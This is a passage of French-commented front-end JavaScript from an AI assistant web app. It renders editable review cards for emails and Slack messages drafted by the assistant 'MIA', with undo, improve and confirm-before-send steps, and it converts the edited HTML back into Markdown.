                : (bodyEditable ? `<div class="mail-draft-hint mail-draft-edit-hint">${MAIL_DRAFT_ICONS.pencil} ${escHtml(t('Cliquez dans le message pour le modifier directement.'))}</div>` : '')}
            ${(p.impacts || []).length ? `<div class="mail-draft-foot">${MAIL_DRAFT_ICONS.mail}<span>${(p.impacts || []).map(i => `<span class="mail-draft-impact">${escHtml(String(i))}</span>`).join('')}</span></div>` : ''}
            ${provenanceHtml(p)}
        </div>`;

    // --- Panneau d'amélioration -------------------------------------------
    if (mode === 'improve') {
        const chips = (m.presets || []).map(pr =>
            `<button type="button" class="mail-draft-chip" data-act="preset" data-preset="${escAttr(String(pr.key))}">${escHtml(String(pr.label))}</button>`
        ).join('');
        html += `
        <div class="mail-draft-panel">
            <div class="mail-draft-panel-head">
                <span class="mail-draft-panel-title">${MAIL_DRAFT_ICONS.sparkles} ${escHtml(t('Que voulez-vous changer ?'))}</span>
                <button type="button" class="mail-draft-panel-close" data-act="panel-close" aria-label="${escAttr(t('Fermer'))}">${MAIL_DRAFT_ICONS.close}</button>
            </div>
            <div class="mail-draft-chips">${chips}</div>
            <div class="mail-draft-instruction-row">
                <input class="mail-draft-instruction" maxlength="500" autocomplete="off"
                    placeholder="${escAttr(t('Ou dites-le avec vos mots : « propose un créneau jeudi matin »…'))}">
                <button type="button" class="drive-confirm-btn drive-confirm-approve mail-draft-apply" data-act="apply">${escHtml(t('Appliquer'))}</button>
            </div>
        </div>`;
    }

    // --- État (attente, erreur, issue) AVANT les actions : sur mobile les
    // boutons s'empilent, un message posé sous eux sortait de l'écran au
    // moment précis où l'on vient de taper. resolveDriveAction écrit dans ce
    // même élément et retire les actions : l'ordre lui est indifférent.
    html += `<div class="drive-confirm-status"${opts.error || opts.busy ? '' : ' hidden'}>${opts.busy
        ? `<span class="mail-draft-spinner" aria-hidden="true"></span>${escHtml(String(opts.busy))}`
        : (opts.error ? '⚠ ' + escHtml(String(opts.error)) : '')}${opts.error && opts.link
        ? ` <a href="${escAttr(String(opts.link.href))}">${escHtml(String(opts.link.label))}</a>` : ''}</div>`;

    // Repère « à la voix » (conversation vocale) : ce qui se dit dans CE mode.
    if (!opts.busy) {
        html += voiceHintHtml(mode === 'send-confirm'
            ? t('À la voix : « confirmer » pour envoyer, ou « retour ».')
            : (mode === 'improve'
                ? t('À la voix : dites ce qu\'il faut changer, ou « retour ».')
                : t('À la voix : « envoyer », « créer le brouillon », « plus court », « abandonner »…')));
    }

    html += mailDraftActionsHtml(card, mode, fields);

    card.innerHTML = html;
    card.dataset.mode = mode;
    card.__bodyDirty = false;
    card.classList.toggle('is-busy', !!opts.busy);
    if (opts.busy) {
        card.querySelectorAll('button, input').forEach(el => { el.disabled = true; });
    }
    // Liens du corps : jamais une navigation dans l'onglet de la conversation.
    card.querySelectorAll('.mail-draft-body a').forEach(a => { a.target = '_blank'; a.rel = 'noopener'; });
    // Focus automatique sur les seuls pointeurs fins : au doigt, il ferait
    // surgir le clavier (et défiler la page) avant que l'on ait choisi entre
    // un préréglage et une consigne libre.
    const finePointer = window.matchMedia('(hover: hover) and (pointer: fine)').matches;
    if (mode === 'improve' && finePointer) {
        card.querySelector('.mail-draft-instruction')?.focus();
    }
}

/** Plus rien d'éditable : issue exécutée, abandonnée, ou en cours d'exécution. */
function lockMailDraftEditor(card) {
    card.querySelectorAll('.mail-draft-editable').forEach(el => {
        el.removeAttribute('contenteditable');
        el.classList.remove('mail-draft-editable');
    });
    card.querySelectorAll('.mail-draft-input').forEach(el => {
        el.readOnly = true;
        if (el.name === 'cc' && el.value === '') el.closest('.mail-draft-row')?.remove();
    });
    card.querySelector('.mail-draft-envelope')?.classList.remove('is-editable');
    card.querySelector('.mail-draft-edit-hint')?.remove();
}

/** Message d'état posé EN PLACE, sans repeindre la carte (les modifications en cours survivent). */
function setMailDraftStatus(card, msg) {
    const statusEl = card.querySelector('.drive-confirm-status');
    if (!statusEl) return;
    statusEl.hidden = !msg;
    statusEl.textContent = msg ? '⚠ ' + msg : '';
}

// ---------------------------------------------------------------------------
// Corps édité → Markdown. Le serveur ne stocke qu'une forme de corps (le
// Markdown restreint que MailHtml convertit) : on y ramène le HTML de
// l'éditeur — paragraphes, retours à la ligne, gras, italique, liens, listes,
// titres, TABLEAUX. Tout le reste (soulignement, styles collés) devient du texte.
// Un bloc oublié ici est perdu à la première retouche : un tableau partait
// cellules collées dans un paragraphe (email envoyé, 2026-12-17).
// ---------------------------------------------------------------------------
const MAIL_MD_BLOCKS = new Set(['p', 'div', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'blockquote', 'ul', 'ol', 'li', 'pre', 'table']);

function mailMdWrap(text, marker) {
    const m = /^(\s*)([\s\S]*?)(\s*)$/.exec(text);
    return m[2] === '' ? text : m[1] + marker + m[2] + marker + m[3];
}

function mailMdInline(node) {
    let out = '';
    node.childNodes.forEach(n => {
        if (n.nodeType === Node.TEXT_NODE) {
            // Dans du HTML, un saut de ligne du SOURCE est un simple blanc.
            out += n.nodeValue.replace(/ /g, ' ').replace(/\s*\n\s*/g, ' ');
            return;
        }
        if (n.nodeType !== Node.ELEMENT_NODE) return;
        const tag = n.tagName.toLowerCase();
        if (tag === 'br') { out += '\n'; return; }
        if (MAIL_MD_BLOCKS.has(tag)) { out += '\n' + mailMdInline(n).trim() + '\n'; return; }
        const inner = mailMdInline(n);
        if (tag === 'strong' || tag === 'b') { out += mailMdWrap(inner, '**'); return; }
        if (tag === 'em' || tag === 'i') { out += mailMdWrap(inner, '*'); return; }
        if (tag === 'a') {
            const href = String(n.getAttribute('href') || '').trim();
            const label = inner.trim();
            if (!/^(https?:|mailto:)/i.test(href) || label === '') { out += inner; return; }
            out += label === href ? href : `[${label.replace(/[[\]]/g, '')}](${href})`;
            return;
        }
        out += inner;
    });
    return out;
}

/**
 * Tableau de l'éditeur → tableau Markdown, lu par MailHtml à l'identique :
 * première rangée = en-tête, ligne de tirets avec l'alignement de chaque
 * colonne (lu dans le style que MailHtml a posé), une rangée par ligne. Une
 * cellule tient sur une ligne (un retour à la ligne y devient un blanc) et
 * sa barre verticale est échappée ; une rangée trop courte est complétée.
 */
function mailTableToMarkdown(table) {
    const rows = [];
    Array.from(table.children).forEach(part => {
        const tag = part.tagName.toLowerCase();
        if (tag === 'tr') rows.push(part);
        else if (tag === 'thead' || tag === 'tbody' || tag === 'tfoot') {
            Array.from(part.children).forEach(tr => { if (tr.tagName.toLowerCase() === 'tr') rows.push(tr); });
        }
    });
    const grid = rows
        .map(tr => Array.from(tr.children).filter(c => /^t[dh]$/i.test(c.tagName)))
        .filter(cells => cells.length);
    if (!grid.length) return '';
    const width = Math.max(...grid.map(cells => cells.length));
    const text = cell => mailMdInline(cell).replace(/\s*\n\s*/g, ' ').trim().replace(/\|/g, '\\|');
    const align = cell => {
        const m = /text-align\s*:\s*(left|right|center)/i.exec(String(cell?.getAttribute('style') || ''))
            || /^(left|right|center)$/i.exec(String(cell?.getAttribute('align') || ''));
        const a = m ? m[1].toLowerCase() : 'left';
        return a === 'right' ? '---:' : (a === 'center' ? ':---:' : '---');
    };
    const line = cells => '| ' + cells.join(' | ') + ' |';
    const pad = cells => cells.concat(Array(width - cells.length).fill(''));
    const head = grid[0];
    const out = [line(pad(head.map(text)))];
    out.push(line(Array.from({ length: width }, (_, k) => align(head[k] || grid.find(r => r[k])?.[k]))));
    grid.slice(1).forEach(cells => out.push(line(pad(cells.map(text)))));
    return out.join('\n');
}

function mailHtmlToMarkdown(root) {
    const blocks = [];
    let buf = '';
    const push = txt => {
        const clean = String(txt).split('\n').map(l => l.replace(/[ \t]+/g, ' ').trim()).join('\n')
            .replace(/\n{3,}/g, '\n\n').trim();
        if (clean !== '') blocks.push(clean);
    };
    const flush = () => { push(buf); buf = ''; };
    const walk = parent => {
        parent.childNodes.forEach(n => {
            if (n.nodeType === Node.ELEMENT_NODE) {
                const tag = n.tagName.toLowerCase();
                if (tag === 'ul' || tag === 'ol') {
                    flush();
                    let i = 1;
                    const items = Array.from(n.children)
                        .filter(li => li.tagName.toLowerCase() === 'li')
                        .map(li => mailMdInline(li).replace(/\s*\n\s*/g, ' ').trim())
                        .filter(Boolean)
                        .map(txt => (tag === 'ul' ? '- ' : (i++) + '. ') + txt);
                    if (items.length) blocks.push(items.join('\n'));
                    return;
                }
                if (tag === 'table') {
                    flush();
                    const md = mailTableToMarkdown(n);
                    if (md) blocks.push(md);
                    return;
                }
                if (tag === 'div' && Array.from(n.children).some(c => MAIL_MD_BLOCKS.has(c.tagName.toLowerCase()))) {
                    flush();
                    walk(n);
                    return;
                }
                if (MAIL_MD_BLOCKS.has(tag)) {
                    flush();
                    let txt = mailMdInline(n);
                    // MailHtml : « # » → h3, « ## » → h4.
                    if (/^h[1-3]$/.test(tag)) txt = '# ' + txt.replace(/\s*\n\s*/g, ' ').trim();
                    else if (/^h[4-6]$/.test(tag)) txt = '## ' + txt.replace(/\s*\n\s*/g, ' ').trim();
                    push(txt);
                    return;
                }
                if (tag === 'br') { buf += '\n'; return; }
                const wrap = document.createElement('span');
                wrap.appendChild(n.cloneNode(true));
                buf += mailMdInline(wrap);
                return;
            }
            if (n.nodeType === Node.TEXT_NODE) {
                buf += n.nodeValue.replace(/ /g, ' ').replace(/\s*\n\s*/g, ' ');
            }
        });
    };
    walk(root);
    flush();
    return blocks.join('\n\n');
}

/**
 * Modifications de l'aperçu pas encore enregistrées, sous la forme attendue
 * par /mail-draft/revise : seuls les champs CHANGÉS (un champ absent reste
 * inchangé côté serveur). Le corps n'est lu que s'il a été touché — le
 * reconvertir sans modification réécrirait le Markdown du modèle pour rien.
 */
function readMailDraftEditor(card) {
    const saved = mailDraftFields(card);
    const fields = {};
    card.querySelectorAll('.mail-draft-input').forEach(el => {
        if (!el.disabled && !el.readOnly && el.value !== saved[el.name]) fields[el.name] = el.value;
    });
    const body = card.querySelector('.mail-draft-editable');
    if (body && card.__bodyDirty && !saved.tronque) fields.corps = mailHtmlToMarkdown(body);
    return fields;
}

/**
 * Enregistre les modifications en attente, SANS repeindre la carte.
 * Renvoie true si l'état enregistré côté serveur est celui qu'affiche la
 * carte (rien à faire, ou enregistrement réussi) ; false sinon — l'appelant
 * n'exécute alors AUCUNE issue : envoyer ou créer le brouillon partirait de
 * l'ancienne version.
 */
async function flushMailDraftEdits(card) {
    if (card.__saving) {
        const ok = await card.__saving;
        if (!ok) return false;
    }
    const fields = readMailDraftEditor(card);
    if (!Object.keys(fields).length) return true;
    if ('corps' in fields && fields.corps.trim() === '') {
        setMailDraftStatus(card, t('Le message est vide.'));
        return false;
    }
    card.__bodyDirty = false; // une frappe PENDANT l'enregistrement le repasse à vrai
    card.__saving = saveMailDraftFields(card, fields);
    try {
        return await card.__saving;
    } finally {
        card.__saving = null;
    }
}

async function saveMailDraftFields(card, fields) {
    const before = mailDraftFields(card);
    const fd = new FormData();
    fd.append('action_id', card.dataset.actionId || '');
    fd.append('mode', 'edit');
    ['destinataire', 'cc', 'objet', 'corps'].forEach(k => { if (k in fields) fd.append(k, fields[k]); });
    let data = null;
    try {
        const res = await fetchWithSessionGuard(`/chat/${convId()}/mail-draft/revise`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (err) {
        data = { error: t('Réseau indisponible — réessayez.') };
    }
    if (!(data && data.ok && data.preview && data.preview.mail)) {
        if ('corps' in fields) card.__bodyDirty = true;
        setMailDraftStatus(card, String((data && data.error) || t('Erreur inattendue.')));
        return false;
    }
    card.__history.push(before);
    card.__preview = Object.assign({ id: card.dataset.actionId }, data.preview);
    const saved = mailDraftFields(card);
    // Adresses normalisées par le serveur (« a@x.fr;b@x.fr » → « a@x.fr,
    // b@x.fr ») : le champ reprend la forme enregistrée s'il n'a pas bougé
    // depuis — sinon il paraîtrait modifié et repartirait au prochain envoi.
    card.querySelectorAll('.mail-draft-input').forEach(el => {
        if (el.name in fields && el.value === fields[el.name]) el.value = saved[el.name];
    });
    setMailDraftStatus(card, '');
    const head = card.querySelector('.mail-draft-head');
    head?.querySelector('.mail-draft-version')?.remove();
    head?.insertAdjacentHTML('beforeend', mailDraftVersionHtml(card.__preview.mail));
    // « Version précédente » apparaît, INSÉRÉ sans remplacer la rangée : le
    // focus peut avoir quitté la carte vers un de ses boutons (Safari ne
    // donne pas le focus au bouton cliqué), un bouton remplacé entre
    // l'appui et le relâchement perdrait le clic.
    const discard = card.querySelector('.mail-draft-actions .mail-draft-discard');
    if (discard && !card.querySelector('[data-act="undo"]')) {
        discard.insertAdjacentHTML('beforebegin',
            `<button type="button" class="drive-confirm-btn mail-draft-btn-ghost" data-act="undo">${MAIL_DRAFT_ICONS.undo} ${escHtml(t('Version précédente'))}</button>`);
    }
    return true;
}

function onMailDraftCardInput(e) {
    if (e.target && e.target.closest && e.target.closest('.mail-draft-editable')) {
        e.currentTarget.__bodyDirty = true;
    }
}

/** Coller = du TEXTE : ni styles, ni images, ni tableaux venus d'ailleurs. */
function onMailDraftCardPaste(e) {
    if (!e.target.closest || !e.target.closest('.mail-draft-editable')) return;
    const text = (e.clipboardData || window.clipboardData)?.getData('text/plain');
    if (typeof text !== 'string') return;
    e.preventDefault();
    document.execCommand('insertText', false, text);
}

function onMailDraftCardFocusin(e) {
    // Entrée = un nouveau paragraphe, pas une <div> (Chrome) : le HTML
    // produit reste celui que mailHtmlToMarkdown sait relire.
    if (e.target.closest && e.target.closest('.mail-draft-editable')) {
        try { document.execCommand('defaultParagraphSeparator', false, 'p'); } catch (err) { /* navigateur sans cette commande */ }
    }
}

/** Le focus QUITTE la carte : ce qui a été modifié est enregistré. */
function onMailDraftCardFocusout(e) {
    const card = e.currentTarget;
    if (e.relatedTarget && card.contains(e.relatedTarget)) return;
    if (card.classList.contains('is-busy') || card.classList.contains('is-done') || card.classList.contains('is-cancelled')) return;
    flushMailDraftEdits(card);
}

function onMailDraftCardKeydown(e) {
    const card = e.currentTarget;
    if (card.classList.contains('is-busy')) return;
    if (e.target.classList.contains('mail-draft-instruction') && e.key === 'Enter') {
        e.preventDefault();
        runMailDraftAct(card, 'apply', null);
        return;
    }
    if (e.target.classList.contains('mail-draft-input') && e.key === 'Enter') {
        // Entrée dans un champ d'en-tête : enregistrer, jamais soumettre.
        e.preventDefault();
        flushMailDraftEdits(card);
        return;
    }
    if (e.key === 'Enter' && (e.ctrlKey || e.metaKey) && card.dataset.mode !== 'send-confirm') {
        e.preventDefault();
        flushMailDraftEdits(card);
        return;
    }
    if (card.dataset.mode === 'send-confirm' && e.key === 'Escape') {
        // Échap renonce ; aucune touche ne confirme (cf. mailDraftActionsHtml).
        e.preventDefault();
        paintMailDraftCard(card, 'preview');
    }
}

/**
 * Clic « Envoyer » : ouvre la confirmation, ou — envoi indisponible pour
 * cette connexion — affiche la raison rendue par le serveur avec le chemin
 * vers la page Connexions. Le bouton reste visible et cliquable dans les deux
 * cas : c'est le clic qui explique.
 */
function askMailDraftSend(card) {
    const m = (card.__preview && card.__preview.mail) || {};
    const envoi = (m.envoi && typeof m.envoi === 'object') ? m.envoi : { possible: true };
    if (envoi.possible === false) {
        const service = String(m.service || 'gmail');
        paintMailDraftCard(card, 'preview', {
            error: String(envoi.raison || t('Envoi indisponible pour cette connexion.')),
            link:  { href: '/settings/connections#connector-' + service, label: t('Ouvrir Réglages → Comptes connectés') },
        });
        return 'unavailable';
    }
    paintMailDraftCard(card, 'send-confirm');
    return 'confirm';
}

function onMailDraftCardClick(e) {
    const btn = e.target.closest('[data-act]');
    if (!btn) return;
    const card = e.currentTarget;
    if (card.classList.contains('is-busy') || btn.disabled) return;
    runMailDraftAct(card, btn.dataset.act, btn);
}

/**
 * Toute issue passe d'abord par flushMailDraftEdits : ce qui est exécuté,
 * amélioré ou remplacé est TOUJOURS la version affichée. Un enregistrement
 * refusé arrête là (le message d'erreur est déjà dans la carte).
 *
 * UN SEUL chemin pour le clic ET pour la voix : la conversation vocale
 * appelle cette même fonction (cf. runVoiceCardCommand), avec `extra` à la
 * place du bouton — {preset} pour un préréglage, {instruction} pour une
 * consigne dictée (act 'instruct'). Rend l'issue, que la voix annonce :
 * celle de resolveDriveAction pour une exécution, sinon 'confirm' |
 * 'unavailable' (envoi), 'panel' | 'closed' | 'back', 'revised' | 'error',
 * 'refused' (modification refusée à l'enregistrement), 'busy', 'none'.
 */
async function runMailDraftAct(card, act, btn, extra) {
    if (card.__acting) return 'busy';
    card.__acting = true;
    try {
        if (act === 'cancel') return await resolveDriveAction(card, 'cancel');
        if (act === 'send-confirm') return await resolveDriveAction(card, 'send');
        if (act === 'send-cancel') { paintMailDraftCard(card, 'preview'); return 'back'; }
        if (!(await flushMailDraftEdits(card))) return 'refused';
        switch (act) {
            case 'approve':     return await resolveDriveAction(card, 'approve');
            case 'send':        return askMailDraftSend(card);
            case 'improve':     paintMailDraftCard(card, card.dataset.mode === 'improve' ? 'preview' : 'improve'); return 'panel';
            case 'panel-close': paintMailDraftCard(card, 'preview'); return 'closed';
            case 'preset':      return await reviseMailDraft(card, 'improve', {}, { preset: (extra && extra.preset) || (btn && btn.dataset.preset) || '' });
            case 'instruct':    return await reviseMailDraft(card, 'improve', {}, { instruction: String((extra && extra.instruction) || '').slice(0, 500) });
            case 'apply':       return await applyMailDraftInstruction(card);
            case 'undo':        return await restorePreviousMailDraft(card);
            default:            return 'none';
        }
    } finally {
        card.__acting = false;
    }
}

async function applyMailDraftInstruction(card) {
    const input = card.querySelector('.mail-draft-instruction');
    const instruction = (input?.value || '').trim();
    if (instruction === '') {
        input?.focus();
        return 'none';
    }
    return reviseMailDraft(card, 'improve', {}, { instruction });
}

async function restorePreviousMailDraft(card) {
    const prev = card.__history.pop();
    if (!prev) return 'none';
    const fields = { destinataire: prev.destinataire, cc: prev.cc, objet: prev.objet };
    if (!prev.tronque) fields.corps = prev.corps;
    return reviseMailDraft(card, 'edit', fields, { restore: true, snapshot: prev });
}

/**
 * Révision qui REMPLACE l'affichage (amélioration par MIA, retour à une
 * version précédente) : enregistrée côté serveur puis repeinte depuis sa
 * réponse. extra : {preset} | {instruction} (mode improve), {restore,
 * snapshot} (rien n'est empilé, et la version retirée de la pile y revient
 * si l'appel échoue). Les modifications à la main, elles, passent par
 * flushMailDraftEdits. Rend 'revised' (nouvelle version affichée) ou 'error'
 * (la raison est dans la carte).
 */
async function reviseMailDraft(card, mode, fields, extra) {
    const busyLabel = mode === 'improve' ? t('MIA réécrit le message…') : t('Enregistrement…');
    paintMailDraftCard(card, 'preview', { busy: busyLabel });

    const fd = new FormData();
    fd.append('action_id', card.dataset.actionId || '');
    fd.append('mode', mode);
    ['destinataire', 'cc', 'objet', 'corps'].forEach(k => { if (k in fields) fd.append(k, fields[k]); });
    if (extra.preset)      fd.append('preset', extra.preset);
    if (extra.instruction) fd.append('instruction', extra.instruction);
    if (extra.restore)     fd.append('restore', '1');

    let data = null;
    try {
        const res = await fetchWithSessionGuard(`/chat/${convId()}/mail-draft/revise`, {
            method: 'POST', headers: { 'X-CSRF-Token': csrfToken }, body: fd,
        });
        data = await res.json();
    } catch (err) {
        data = { error: t('Réseau indisponible — réessayez.') };
    }

    if (data && data.ok && data.preview && data.preview.mail) {
        if (!extra.restore) card.__history.push(mailDraftFields(card));
        card.__preview = Object.assign({ id: card.dataset.actionId }, data.preview);
        paintMailDraftCard(card, 'preview');
        // Réécriture par MIA : son coût rejoint aussitôt le total et le solde.
        if (data.conversation_credits_total !== undefined) {
            applyConversationCreditsTotal(data.conversation_credits_total);
            applyQuotaStatus(data.quota_status || null);
        }
        return 'revised';
    }
    if (extra.restore && extra.snapshot) card.__history.push(extra.snapshot);
    if (data && handleQuotaExceededPayload(data)) {
        // Le serveur nomme la cause (quota personnel, budget de l'organisation) ;
        // la modification à la main, elle, ne coûte rien et reste ouverte.
        paintMailDraftCard(card, 'preview', { error: String(data.error || t('Quota mensuel atteint : l\'amélioration par MIA est indisponible, la modification à la main reste possible.')) });
        return 'error';
    }
    const msg = String((data && data.error) || t('Erreur inattendue.'));
    paintMailDraftCard(card, mode === 'improve' ? 'improve' : 'preview', { error: msg });
    if (extra.instruction) {
        const input = card.querySelector('.mail-draft-instruction');
        if (input) input.value = extra.instruction;
    }
    return 'error';
}

// =========================================================
// CARTE DE RELECTURE D'UN MESSAGE SLACK (avant publication)
// =========================================================
// Variante de la carte d'approbation quand le payload porte un bloc `slack`
// (SlackDraftReview::block, côté serveur) : le message tel que Slack
// l'affichera — où il part (canal, personne, fil), le texte mis en forme par
// SlackMrkdwn::toHtml, les fichiers joints — et quatre issues : PUBLIER (ou
// ENVOYER pour un message direct) d'un clic, le faire AMÉLIORER par MIA
// (mêmes préréglages que l'email), revenir à la VERSION PRÉCÉDENTE,
// l'ABANDONNER.
//
// Même principe que la carte d'un email : L'APERÇU EST L'ÉDITEUR. Le texte
// rendu est `contenteditable` ; modifié, il est ramené en Markdown
// (`slackHtmlToMarkdown`) et enregistré (POST /chat/{id}/slack-draft/revise)
// AVANT toute issue — resolveDriveAction l'appelle d'elle-même (clic, voix,
// lot) : jamais une publication de l'ancienne version. La destination, elle,
// ne se modifie pas ici (résolue par le serveur, imposée dans un workflow).
//
// Les gestionnaires de saisie de la carte email (input, collage, Entrée =
// paragraphe) sont partagés : ils ne regardent que `.mail-draft-editable`.
// Le HTML du corps vient du serveur (tout échappé, liens http(s)/mailto
// seulement) : il est injecté tel quel.
const SLACK_DRAFT_ICON = '<svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z"/></svg>';

function renderSlackDraftCard(target, data) {
    const card = document.createElement('div');
    card.className = 'drive-confirm-card slack-draft-card';
    card.dataset.actionId = String(data.id);
    card.__preview = data;
    card.__history = [];
    card.__bodyDirty = false;
    card.addEventListener('click', onSlackDraftCardClick);
    card.addEventListener('keydown', onSlackDraftCardKeydown);
    card.addEventListener('input', onMailDraftCardInput);
    card.addEventListener('paste', onMailDraftCardPaste);
    card.addEventListener('focusin', onMailDraftCardFocusin);
    card.addEventListener('focusout', onSlackDraftCardFocusout);
    paintSlackDraftCard(card, 'preview');
    target.appendChild(card);
    return card;
}

/** Bloc `slack` du dernier état ENREGISTRÉ. */
function slackDraftState(card) {
    return (card.__preview && card.__preview.slack) || {};
}

/** Le texte affiché : HTML rendu par le serveur, ou le texte brut mis en paragraphes (message trop long). */
function slackDraftBodyHtml(s) {
    if (s.texte_html) return String(s.texte_html);
    return String(s.texte || '').split(/\n{2,}/)
        .map(par => '<p>' + escHtml(par).replace(/\n/g, '<br>') + '</p>').join('');
}

/** Libellé du bouton qui publie : le geste dit où part le message. */
function slackDraftPublishLabel(s) {
    if (s.direct) return t('Envoyer');
    if (s.fil) return t('Répondre dans le fil');
    return t('Publier');
}

/** Rangée d'actions. */
function slackDraftActionsHtml(card, mode) {
    const s = slackDraftState(card);
    return `
        <div class="drive-confirm-actions mail-draft-actions slack-draft-actions">
            <button type="button" class="drive-confirm-btn drive-confirm-approve mail-draft-btn-send" data-act="approve">${MAIL_DRAFT_ICONS.plane} ${escHtml(slackDraftPublishLabel(s))}</button>
            <button type="button" class="drive-confirm-btn mail-draft-btn-ghost${mode === 'improve' ? ' is-active' : ''}" data-act="improve">${MAIL_DRAFT_ICONS.sparkles} ${escHtml(t('Améliorer'))}</button>
            ${card.__history.length ? `<button type="button" class="drive-confirm-btn mail-draft-btn-ghost" data-act="undo">${MAIL_DRAFT_ICONS.undo} ${escHtml(t('Version précédente'))}</button>` : ''}
            <button type="button" class="drive-confirm-btn drive-confirm-cancel mail-draft-discard" data-act="cancel">${escHtml(t('Abandonner'))}</button>
        </div>`;
}

/**
 * Repeint toute la carte depuis card.__preview (les modifications non
 * enregistrées sont PERDUES : les appelants passent d'abord par
 * flushSlackDraftEdits).
 * mode : 'preview' (relecture, texte éditable en place) |
 *        'improve' (panneau de consignes ouvert sous l'aperçu).
 * opts : {error} message à afficher, {busy} libellé d'attente (lecture seule).
 */
function paintSlackDraftCard(card, mode = 'preview', opts = {}) {
    const p = card.__preview || {};
    const s = slackDraftState(card);
    const icon = escAttr(String(p.icone || '/assets/img/slack.svg'));
    const editable = !opts.busy && s.modifiable !== false && !s.tronque;

    let html = `
        <div class="mail-draft-head">
            <img src="${icon}" alt="" width="20" height="20">
            <div class="mail-draft-head-text">
                <div class="drive-confirm-title">${escHtml(String(p.action || 'Slack'))}</div>
                <div class="drive-confirm-sub">${escHtml(t('Relisez le message : rien ne sera publié sans votre accord.'))}</div>
            </div>
            ${mailDraftVersionHtml(s)}
        </div>`;

    // --- Où il part, puis le message ---------------------------------------
    const ouKey = s.direct ? t('À') : t('Dans');
    let ou = escHtml(String(s.destination || p.fichier || ''));
    if (s.direct) ou += ` <span class="slack-draft-tag">${escHtml(t('message direct'))}</span>`;
    if (s.fil) ou += ` <span class="slack-draft-tag">${escHtml(t('dans le fil'))}</span>`;
    const fichiers = Array.isArray(s.fichiers) ? s.fichiers.filter(Boolean) : [];
    html += `
        <div class="mail-draft-envelope slack-draft-envelope${editable ? ' is-editable' : ''}">
            <div class="mail-draft-meta">
                <div class="mail-draft-row"><span class="mail-draft-key">${escHtml(ouKey)}</span>
                    <span class="mail-draft-val slack-draft-dest">${ou}</span></div>
                ${fichiers.length ? `<div class="mail-draft-row"><span class="mail-draft-key">${escHtml(t('Fichiers'))}</span>
                    <span class="mail-draft-val">${fichiers.map(f => '« ' + escHtml(String(f)) + ' »').join(', ')}</span></div>` : ''}
            </div>
            <div class="mail-draft-body slack-draft-body${editable ? ' mail-draft-editable' : ''}"${editable
                ? ` contenteditable="true" role="textbox" aria-multiline="true" spellcheck="true" aria-label="${escAttr(t('Texte du message'))}"`
                : ''}>${slackDraftBodyHtml(s)}</div>
            ${s.tronque
                ? `<div class="mail-draft-hint">${escHtml(t('Seul l\'aperçu est raccourci : le message complet sera publié.'))}</div>`
                : (editable
                    ? `<div class="mail-draft-hint mail-draft-edit-hint">${MAIL_DRAFT_ICONS.pencil} ${escHtml(t('Cliquez dans le message pour le modifier directement.'))}</div>`
                    : (s.modifiable === false && !opts.busy ? `<div class="mail-draft-hint">${escHtml(t('Message trop long pour être modifié ici : demandez à MIA de le raccourcir, ou publiez-le tel quel.'))}</div>` : ''))}
            ${(p.impacts || []).length ? `<div class="mail-draft-foot">${SLACK_DRAFT_ICON}<span>${(p.impacts || []).map(i => `<span class="mail-draft-impact">${escHtml(String(i))}</span>`).join('')}</span></div>` : ''}
            ${provenanceHtml(p)}
        </div>`;

    if (mode === 'improve') {
        const chips = (s.presets || []).map(pr =>
            `<button type="button" class="mail-draft-chip" data-act="preset" data-preset="${escAttr(String(pr.key))}">${escHtml(String(pr.label))}</button>`
        ).join('');
        html += `
        <div class="mail-draft-panel">
            <div class="mail-draft-panel-head">
                <span class="mail-draft-panel-title">${MAIL_DRAFT_ICONS.sparkles} ${escHtml(t('Que voulez-vous changer ?'))}</span>
                <button type="button" class="mail-draft-panel-close" data-act="panel-close" aria-label="${escAttr(t('Fermer'))}">${MAIL_DRAFT_ICONS.close}</button>
            </div>
            <div class="mail-draft-chips">${chips}</div>
            <div class="mail-draft-instruction-row">
                <input class="mail-draft-instruction" maxlength="500" autocomplete="off"
                    placeholder="${escAttr(t('Ou dites-le avec vos mots : « ajoute la date de livraison »…'))}">
                <button type="button" class="drive-confirm-btn drive-confirm-approve mail-draft-apply" data-act="apply">${escHtml(t('Appliquer'))}</button>
            </div>
        </div>`;
    }

    // État AVANT les actions (cf. paintMailDraftCard : sous des boutons
    // empilés, il sortait de l'écran au doigt).
    html += `<div class="drive-confirm-status"${opts.error || opts.busy ? '' : ' hidden'}>${opts.busy
        ? `<span class="mail-draft-spinner" aria-hidden="true"></span>${escHtml(String(opts.busy))}`
        : (opts.error ? '⚠ ' + escHtml(String(opts.error)) : '')}</div>`;

    if (!opts.busy) html += voiceHintHtml(t('À la voix : « approuver » ou « annuler ».'));
    html += slackDraftActionsHtml(card, mode);

    card.innerHTML = html;
    card.dataset.mode = mode;
    card.__bodyDirty = false;
    card.classList.toggle('is-busy', !!opts.busy);
    if (opts.busy) card.querySelectorAll('button, input').forEach(el => { el.disabled = true; });
    card.querySelectorAll('.slack-draft-body a').forEach(a => { a.target = '_blank'; a.rel = 'noopener'; });
    if (mode === 'improve' && window.matchMedia('(hover: hover) and (pointer: fine)').matches) {
        card.querySelector('.mail-draft-instruction')?.focus();
    }
}

/** Plus rien d'éditable : publication en cours, faite ou abandonnée. */
function lockSlackDraftEditor(card) {
    card.querySelectorAll('.mail-draft-editable').forEach(el => {
        el.removeAttribute('contenteditable');
        el.classList.remove('mail-draft-editable');
    });
    card.querySelector('.slack-draft-envelope')?.classList.remove('is-editable');
    card.querySelector('.mail-draft-edit-hint')?.remove();
}

// ---------------------------------------------------------------------------
// Texte édité → Markdown, la forme que le serveur convertit en mrkdwn
// (SlackMrkdwn::toMrkdwn). Plus large que celui de l'email : Slack affiche
// aussi le barré, le code et les citations, que l'aperçu rend.
// ---------------------------------------------------------------------------
const SLACK_MD_BLOCKS = new Set(['p', 'div', 'h1', 'h2', 'h3', 'h4', 'h5', 'h6', 'blockquote', 'ul', 'ol', 'li', 'pre', 'table']);

function slackMdInline(node) {
    let out = '';
    node.childNodes.forEach(n => {
        if (n.nodeType === Node.TEXT_NODE) {
            out += n.nodeValue.replace(/\u00a0/g, ' ').replace(/\s*\n\s*/g, ' ');
            return;
        }
        if (n.nodeType !== Node.ELEMENT_NODE) return;
        const tag = n.tagName.toLowerCase();
        if (tag === 'br') { out += '\n'; return; }
